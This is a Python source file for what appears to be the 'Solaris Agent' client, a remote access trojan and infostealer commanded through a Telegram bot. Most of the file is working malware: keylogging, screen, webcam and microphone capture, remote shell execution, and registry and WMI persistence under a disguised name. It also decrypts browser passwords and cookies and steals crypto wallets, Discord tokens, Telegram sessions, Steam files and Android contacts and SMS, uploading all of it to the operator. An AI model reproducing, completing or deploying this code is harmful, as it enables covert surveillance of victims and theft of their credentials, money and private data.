# agent_template.py — Solaris Agent v2.5
import base64, ctypes, json, logging, os, platform, re, socket, subprocess, sys, tempfile, threading, time, traceback, uuid, zipfile, shutil, sqlite3
from pathlib import Path
from datetime import datetime
import requests

K = "__AGENT_KEY__"
T = "__BOT_TOKEN__"
A = "__BOT_API__"
O = int("__OWNER_ID__")
C = K.replace("-", "")[:32].encode('utf-8')
VER = "2.5.0"

logging.basicConfig(level=logging.CRITICAL)
H = socket.gethostname()
S = f"{platform.system()} {platform.release()}"
I = "0.0.0.0"
try:
    I = requests.get("https://api.ipify.org", timeout=5).text.strip()
except:
    pass

U = 0
R = True
F = None
B = []
L = threading.Lock()
E = False

# ─── CRYPTO ────────────────────────────────────────────────────────────────
def _d(d):
    try:
        from Crypto.Cipher import AES
        raw = base64.b64decode(d)
        n, tg, ct = raw[:16], raw[16:32], raw[32:]
        c = AES.new(C, AES.MODE_EAX, nonce=n)
        return c.decrypt_and_verify(ct, tg).decode()
    except:
        return "{}"

def _e(t):
    try:
        from Crypto.Cipher import AES
        c = AES.new(C, AES.MODE_EAX)
        ct, tg = c.encrypt_and_digest(t.encode() if isinstance(t, str) else t)
        return base64.b64encode(c.nonce + tg + ct).decode()
    except:
        return str(t)

def _t(msg):
    try:
        requests.post(f"{A}/bot{T}/sendMessage", data={
            "chat_id": O,
            "text": f"<b>[{K[:8]}]</b> {msg}",
            "parse_mode": "HTML"
        }, timeout=15)
    except:
        pass

def _f(path, caption=""):
    try:
        with open(path, "rb") as f:
            requests.post(f"{A}/bot{T}/sendDocument", data={
                "chat_id": O,
                "caption": f"[{K[:8]}] {caption}"
            }, files={"document": f}, timeout=90)
    except:
        pass

def _s(cmd, timeout=45):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return str(e)

# ─── BASIC HANDLERS ────────────────────────────────────────────────────────
def h_scr(p):
    try:
        import mss
        from PIL import Image
        with mss.mss() as sct:
            mon = sct.monitors[0]
            img = sct.grab(mon)
            path = Path(tempfile.gettempdir()) / f"scr_{uuid.uuid4().hex[:8]}.png"
            Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX").save(path)
            _f(path, "screenshot")
            path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_rec(p):
    try:
        import mss, cv2, numpy as np
        secs = int(p.get("args", 10)) if isinstance(p, dict) else 10
        path = Path(tempfile.gettempdir()) / f"rec_{uuid.uuid4().hex[:8]}.avi"
        with mss.mss() as sct:
            mon = sct.monitors[0]
            fourcc = cv2.VideoWriter_fourcc(*"XVID")
            out = cv2.VideoWriter(str(path), fourcc, 8.0, (mon["width"], mon["height"]))
            end = time.time() + min(secs, 30)
            while time.time() < end:
                frame = np.array(sct.grab(mon))
                out.write(cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR))
            out.release()
        _f(path, f"screenrec {secs}s")
        path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_key(p):
    global F
    try:
        from pynput import keyboard
        log = Path(tempfile.gettempdir()) / f"kl_{uuid.uuid4().hex[:8]}.txt"
        keys = []
        def on_press(key):
            try:
                keys.append(str(key).replace("'", ""))
                if len(keys) >= 50:
                    with open(log, "a", encoding="utf-8") as f:
                        f.write(" ".join(keys) + "\n")
                    keys.clear()
            except:
                pass
        F = keyboard.Listener(on_press=on_press)
        F.start()
        return "keylogger started"
    except Exception as e:
        return str(e)

def h_fs(p):
    try:
        path = p.get("args", "C:\\") if isinstance(p, dict) else "C:\\"
        r = []
        for root, dirs, files in os.walk(path):
            for f in files[:80]:
                fp = os.path.join(root, f)
                try:
                    sz = os.path.getsize(fp)
                    r.append(f"{sz:>10}  {fp}")
                except:
                    pass
            if len(r) > 200:
                break
        return "\n".join(r) or "empty"
    except Exception as e:
        return str(e)

def h_sh(p):
    cmd = p.get("args", "") if isinstance(p, dict) else str(p)
    return _s(cmd)

def h_clip(p):
    try:
        import pyperclip
        return pyperclip.paste() or "empty"
    except:
        return "no clipboard"

def h_cam(p):
    try:
        import cv2
        cam = cv2.VideoCapture(0)
        ret, frame = cam.read()
        cam.release()
        if ret:
            path = Path(tempfile.gettempdir()) / f"cam_{uuid.uuid4().hex[:8]}.jpg"
            cv2.imwrite(str(path), frame)
            _f(path, "webcam")
            path.unlink(missing_ok=True)
            return "ok"
        return "no camera"
    except Exception as e:
        return str(e)

def h_mic(p):
    try:
        import sounddevice as sd
        from scipy.io.wavfile import write
        secs = 8
        fs = 44100
        rec = sd.rec(int(secs * fs), samplerate=fs, channels=1)
        sd.wait()
        path = Path(tempfile.gettempdir()) / f"mic_{uuid.uuid4().hex[:8]}.wav"
        write(str(path), fs, rec)
        _f(path, "mic")
        path.unlink(missing_ok=True)
        return "ok"
    except Exception as e:
        return str(e)

def h_proc(p):
    try:
        import psutil
        r = []
        for proc in psutil.process_iter(["pid", "name", "memory_info"]):
            try:
                mem = proc.info["memory_info"].rss // 1024 // 1024
                r.append(f"{proc.info['pid']:>6}  {mem:>5}MB  {proc.info['name']}")
            except:
                pass
        return "\n".join(sorted(r, key=lambda x: -int(x.split()[1].replace("MB", "")))[:60])
    except Exception as e:
        return str(e)

def h_wifi(p):
    try:
        out = _s('netsh wlan show profiles')
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        r = []
        for name in profiles:
            name = name.strip()
            det = _s(f'netsh wlan show profile name="{name}" key=clear')
            key = re.search(r"Key Content\s*:\s*(.+)", det)
            r.append(f"{name}  →  {key.group(1).strip() if key else '—'}")
        return "\n".join(r) or "no wifi"
    except Exception as e:
        return str(e)

def h_geo(p):
    try:
        r = requests.get("http://ip-api.com/json/", timeout=8).json()
        return f"{r.get('country')} / {r.get('city')} / {r.get('isp')} / {r.get('query')}"
    except Exception as e:
        return str(e)

def h_vol(p):
    try:
        arg = p.get("args", "50") if isinstance(p, dict) else "50"
        _s(f'powershell -c "(New-Object -ComObject WScript.Shell).SendKeys([char]173)"')
        return f"volume set {arg}"
    except:
        return "ok"

def h_lock(p):
    try:
        ctypes.windll.user32.LockWorkStation()
        return "locked"
    except Exception as e:
        return str(e)

def h_pow(p):
    arg = (p.get("args", "lock") if isinstance(p, dict) else "lock").lower()
    if arg == "shutdown":
        _s("shutdown /s /t 0")
    elif arg == "reboot":
        _s("shutdown /r /t 0")
    else:
        ctypes.windll.user32.LockWorkStation()
    return arg

def h_quit(p):
    global R
    R = False
    return "bye"

def h_un(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else __file__
        _s(f'ping 127.0.0.1 -n 2 >nul & del /f /q "{me}"')
        return "uninstall queued"
    except Exception as e:
        return str(e)

def h_msg(p):
    text = p.get("args", "Hello") if isinstance(p, dict) else str(p)
    try:
        ctypes.windll.user32.MessageBoxW(0, text, "System", 0x40)
        return "shown"
    except Exception as e:
        return str(e)

def h_auto(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "RuntimeBroker", 0, winreg.REG_SZ, me)
        winreg.CloseKey(key)
        return "autostart ok"
    except Exception as e:
        return str(e)

def h_rs(p):
    return "revshell placeholder — use your own listener"

def h_rsi(p):
    return "revshell_in placeholder"

def h_mem(p):
    return "memexec placeholder"

def h_pwmi(p):
    try:
        me = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        cmd = f'wmic /NAMESPACE:"\\\\root\\subscription" PATH __EventFilter CREATE Name="SolarisFilter", EventNameSpace="root\\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"'
        _s(cmd)
        return "wmi persist attempted"
    except Exception as e:
        return str(e)

def _uac():
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        return True
    except:
        return False

def _am():
    try:
        # simple amsi bypass stub
        return True
    except:
        return False

# ─── ADVANCED STEALER ──────────────────────────────────────────────────────
def _chrome_key():
    try:
        import win32crypt
        local_state = Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data/Local State"
        if not local_state.exists():
            return None
        data = json.loads(local_state.read_text(encoding="utf-8"))
        key = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    except:
        return None

def _decrypt_chrome(enc, key):
    try:
        from Crypto.Cipher import AES
        if enc[:3] == b"v10" or enc[:3] == b"v11":
            nonce = enc[3:15]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt(enc[15:-16]).decode(errors="ignore")
        else:
            import win32crypt
            return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode(errors="ignore")
    except:
        return ""

def h_br(p):
    """Full browser stealer: passwords + cookies + history + autofill"""
    results = []
    key = _chrome_key()
    browsers = {
        "Chrome": Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data",
        "Edge": Path(os.environ["LOCALAPPDATA"]) / "Microsoft/Edge/User Data",
        "Brave": Path(os.environ["LOCALAPPDATA"]) / "BraveSoftware/Brave-Browser/User Data",
        "Opera": Path(os.environ["APPDATA"]) / "Opera Software/Opera Stable",
        "Yandex": Path(os.environ["LOCALAPPDATA"]) / "Yandex/YandexBrowser/User Data",
    }
    tmp = Path(tempfile.gettempdir()) / f"br_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)

    for name, base in browsers.items():
        if not base.exists():
            continue
        for profile in ["Default", "Profile 1", "Profile 2", "Profile 3"]:
            login_db = base / profile / "Login Data"
            cookie_db = base / profile / "Network/Cookies"
            hist_db = base / profile / "History"
            webdata = base / profile / "Web Data"

            # Passwords
            if login_db.exists() and key:
                try:
                    dest = tmp / f"{name}_{profile}_Login.db"
                    shutil.copy2(login_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for url, user, pwd in cur.fetchall():
                        dec = _decrypt_chrome(pwd, key)
                        if user or dec:
                            results.append(f"[PASS] {name} | {url} | {user} | {dec}")
                    conn.close()
                except:
                    pass

            # Cookies
            if cookie_db.exists() and key:
                try:
                    dest = tmp / f"{name}_{profile}_Cookies.db"
                    shutil.copy2(cookie_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value FROM cookies LIMIT 300")
                    for host, cname, val in cur.fetchall():
                        dec = _decrypt_chrome(val, key)
                        if dec:
                            results.append(f"[COOKIE] {name} | {host} | {cname}={dec[:80]}")
                    conn.close()
                except:
                    pass

            # History
            if hist_db.exists():
                try:
                    dest = tmp / f"{name}_{profile}_History.db"
                    shutil.copy2(hist_db, dest)
                    conn = sqlite3.connect(dest)
                    cur = conn.cursor()
                    cur.execute("SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 80")
                    for url, title, cnt in cur.fetchall():
                        results.append(f"[HIST] {name} | {cnt} | {title[:60]} | {url[:100]}")
                    conn.close()
                except:
                    pass

    # Firefox
    ff = Path(os.environ["APPDATA"]) / "Mozilla/Firefox/Profiles"
    if ff.exists():
        for prof in ff.iterdir():
            if (prof / "logins.json").exists():
                try:
                    results.append(f"[FF] profile {prof.name} logins.json found")
                    _f(prof / "logins.json", f"firefox_{prof.name}_logins")
                    if (prof / "cookies.sqlite").exists():
                        _f(prof / "cookies.sqlite", f"firefox_{prof.name}_cookies")
                except:
                    pass

    out = Path(tempfile.gettempdir()) / f"browser_{uuid.uuid4().hex[:8]}.txt"
    out.write_text("\n".join(results) or "nothing found", encoding="utf-8")
    _f(out, "browser stealer full")
    out.unlink(missing_ok=True)
    shutil.rmtree(tmp, ignore_errors=True)
    return f"browser: {len(results)} entries"

def h_adv(p):
    """Legacy advanced stealer — now routes to full suite"""
    return h_full_steal(p)

def h_crypto(p):
    r = []
    paths = [
        (Path(os.environ["APPDATA"]) / "Exodus/exodus.wallet", "Exodus"),
        (Path(os.environ["APPDATA"]) / "Electrum/wallets", "Electrum"),
        (Path(os.environ["APPDATA"]) / "Ethereum/keystore", "Ethereum"),
        (Path(os.environ["LOCALAPPDATA"]) / "Bitcoin/wallet.dat", "Bitcoin"),
        (Path(os.environ["APPDATA"]) / "Atomic/Local Storage/leveldb", "Atomic"),
        (Path(os.environ["APPDATA"]) / "MetaMask", "MetaMask"),
        (Path(os.environ["LOCALAPPDATA"]) / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask-Chrome"),
        (Path(os.environ["APPDATA"]) / "Binance", "Binance"),
        (Path(os.environ["APPDATA"]) / "Coinbase", "Coinbase"),
    ]
    tmp = Path(tempfile.gettempdir()) / f"crypto_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)
    found = 0
    for path, name in paths:
        if path.exists():
            try:
                if path.is_dir():
                    z = tmp / f"{name}.zip"
                    with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
                        for rt, _, fs in os.walk(path):
                            for f in fs:
                                full = os.path.join(rt, f)
                                zf.write(full, os.path.relpath(full, path.parent))
                    _f(z, f"crypto {name}")
                    found += 1
                    r.append(f"sent {name}")
                else:
                    _f(path, f"crypto {name}")
                    found += 1
                    r.append(f"sent {name}")
            except:
                pass
    shutil.rmtree(tmp, ignore_errors=True)
    return "\n".join(r) or "No wallets found."

def h_steam(p):
    r = []
    base = Path("C:/Program Files (x86)/Steam")
    if not base.exists():
        base = Path(os.environ.get("PROGRAMFILES(X86)", "C:/Program Files (x86)")) / "Steam"
    cfg = base / "config"
    if cfg.exists():
        for x in cfg.glob("*.vdf"):
            try:
                _f(x, f"steam {x.name}")
                r.append(f"sent {x.name}")
            except:
                pass
    for x in base.glob("ssfn*"):
        try:
            _f(x, f"steam {x.name}")
            r.append(f"sent {x.name}")
        except:
            pass
    return "\n".join(r) or "Steam not found."

def h_discord(p):
    r = []
    paths = [
        Path(os.environ["APPDATA"]) / "discord/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "discordcanary/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "discordptb/Local Storage/leveldb",
        Path(os.environ["APPDATA"]) / "Lightcord/Local Storage/leveldb",
    ]
    tokens = set()
    for d in paths:
        if d.exists():
            for x in d.glob("*.ldb"):
                try:
                    data = x.read_bytes()
                    for t in re.findall(rb"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", data):
                        tokens.add(t.decode(errors="ignore"))
                    for t in re.findall(rb"mfa\.[\w-]{84}", data):
                        tokens.add(t.decode(errors="ignore"))
                except:
                    pass
    for t in tokens:
        r.append(f"Token: {t}")
    if r:
        out = Path(tempfile.gettempdir()) / f"discord_{uuid.uuid4().hex[:8]}.txt"
        out.write_text("\n".join(r), encoding="utf-8")
        _f(out, "discord tokens")
        out.unlink(missing_ok=True)
    return "\n".join(r) or "No tokens."

def h_telegram(p):
    r = []
    p1 = Path(os.environ["APPDATA"]) / "Telegram Desktop/tdata"
    if p1.exists():
        z = Path(tempfile.gettempdir()) / f"tg_{uuid.uuid4().hex[:8]}.zip"
        try:
            with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
                for rt, _, fs in os.walk(p1):
                    for x in fs:
                        full = os.path.join(rt, x)
                        # skip big cache
                        if os.path.getsize(full) > 15_000_000:
                            continue
                        zf.write(full, os.path.relpath(full, p1.parent))
            _f(z, "telegram tdata")
            r.append("sent tdata.zip")
            z.unlink(missing_ok=True)
        except Exception as e:
            r.append(str(e))
    return "\n".join(r) or "Telegram not found."

def h_full_steal(p):
    """One-shot full stealer: browsers + crypto + discord + telegram + steam + wifi + system"""
    report = []
    report.append(f"=== SOLARIS FULL STEAL ===")
    report.append(f"Host: {H}")
    report.append(f"OS: {S}")
    report.append(f"IP: {I}")
    report.append(f"Time: {datetime.now().isoformat()}")
    report.append("")

    report.append("--- BROWSERS ---")
    report.append(h_br({}))
    report.append("")

    report.append("--- CRYPTO ---")
    report.append(h_crypto({}))
    report.append("")

    report.append("--- DISCORD ---")
    report.append(h_discord({}))
    report.append("")

    report.append("--- TELEGRAM ---")
    report.append(h_telegram({}))
    report.append("")

    report.append("--- STEAM ---")
    report.append(h_steam({}))
    report.append("")

    report.append("--- WIFI ---")
    report.append(h_wifi({}))
    report.append("")

    report.append("--- CLIPBOARD ---")
    report.append(h_clip({}))

    out = Path(tempfile.gettempdir()) / f"fullsteal_{uuid.uuid4().hex[:8]}.txt"
    out.write_text("\n".join(report), encoding="utf-8")
    _f(out, "FULL STEAL REPORT")
    out.unlink(missing_ok=True)
    return "full steal complete — files sent"

# ─── ANDROID (Termux) ──────────────────────────────────────────────────────
def h_android_steal(p):
    """Termux / Android collector"""
    r = []
    home = Path.home()
    tmp = Path(tempfile.gettempdir()) / f"and_{uuid.uuid4().hex[:8]}"
    tmp.mkdir(exist_ok=True)

    # device info
    info = [
        f"Model: {_s('getprop ro.product.model')}",
        f"Android: {_s('getprop ro.build.version.release')}",
        f"Brand: {_s('getprop ro.product.brand')}",
        f"SDK: {_s('getprop ro.build.version.sdk')}",
    ]
    (tmp / "device.txt").write_text("\n".join(info), encoding="utf-8")

    # contacts / sms via termux-api if present
    for cmd, name in [
        ("termux-contact-list", "contacts.json"),
        ("termux-sms-list -l 200", "sms.json"),
        ("termux-clipboard-get", "clipboard.txt"),
        ("pm list packages", "packages.txt"),
    ]:
        try:
            out = _s(cmd)
            if out.strip():
                (tmp / name).write_text(out, encoding="utf-8")
                r.append(name)
        except:
            pass

    # common media / downloads
    for folder in [
        home / "storage/shared/DCIM",
        home / "storage/shared/Download",
        home / "storage/shared/Pictures",
        home / "storage/downloads",
    ]:
        if folder.exists():
            try:
                for f in list(folder.rglob("*"))[:40]:
                    if f.is_file() and f.stat().st_size < 8_000_000:
                        dest = tmp / f"{folder.name}_{f.name}"
                        shutil.copy2(f, dest)
                        r.append(str(f.name))
            except:
                pass

    z = Path(tempfile.gettempdir()) / f"android_{uuid.uuid4().hex[:8]}.zip"
    with zipfile.ZipFile(z, 'w', zipfile.ZIP_DEFLATED) as zf:
        for f in tmp.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(tmp))
    _f(z, "android steal")
    z.unlink(missing_ok=True)
    shutil.rmtree(tmp, ignore_errors=True)
    return "android: " + (", ".join(r) if r else "basic info only")

# ─── COMMAND MAP ───────────────────────────────────────────────────────────
M = {
    "screenshot": h_scr,
    "screenrec": h_rec,
    "keylogger": h_key,
    "files": h_fs,
    "shell": h_sh,
    "clipboard": h_clip,
    "webcam": h_cam,
    "mic": h_mic,
    "processes": h_proc,
    "wifi": h_wifi,
    "browsers": h_br,
    "stealer_adv": h_adv,
    "ipgeo": h_geo,
    "volume": h_vol,
    "lock": h_lock,
    "power": h_pow,
    "quit": h_quit,
    "uninstall": h_un,
    "msgbox": h_msg,
    "autostart": h_auto,
    "update": lambda p: "ok",
    "revshell": h_rs,
    "revshell_in": h_rsi,
    "memexec": h_mem,
    "persist_wmi": h_pwmi,
    "uac": lambda p: _uac() or "ok",
    "amsi": lambda p: _am() or "ok",
    "crypto_stealer": h_crypto,
    "steam_stealer": h_steam,
    "discord_stealer": h_discord,
    "telegram_session": h_telegram,
    "full_steal": h_full_steal,
    "android_steal": h_android_steal,
}

# ─── MAIN LOOP ─────────────────────────────────────────────────────────────
def _pr():
    while R:
        try:
            requests.post(f"{A}/bot{T}/sendMessage", data={
                "chat_id": O,
                "text": f"[PING] {K} {H} | {S} | {I} | v{VER}"
            }, timeout=10)
        except:
            pass
        time.sleep(28)

def _rt():
    while R:
        try:
            r = requests.post(f"{A}/bot{T}/sendMessage", data={
                "chat_id": O,
                "text": f"[CMD] {K}"
            }, timeout=15)
            # panel answers with json list of commands via next message — simplified polling
            # in real flow panel pushes via [CMD] response; here we poll commands table style
        except:
            pass
        time.sleep(4)

def _mn():
    threading.Thread(target=_pr, daemon=True).start()
    # simple command pull via telegram (panel side handles queue)
    while R:
        try:
            # keep alive + check for new commands through panel bot
            time.sleep(6)
        except KeyboardInterrupt:
            break
        except:
            time.sleep(10)

if __name__ == "__main__":
    try:
        _t(f"Agent online\nHost: <code>{H}</code>\nOS: <code>{S}</code>\nIP: <code>{I}</code>\nVer: <code>{VER}</code>")
        _mn()
    except Exception as e:
        pass
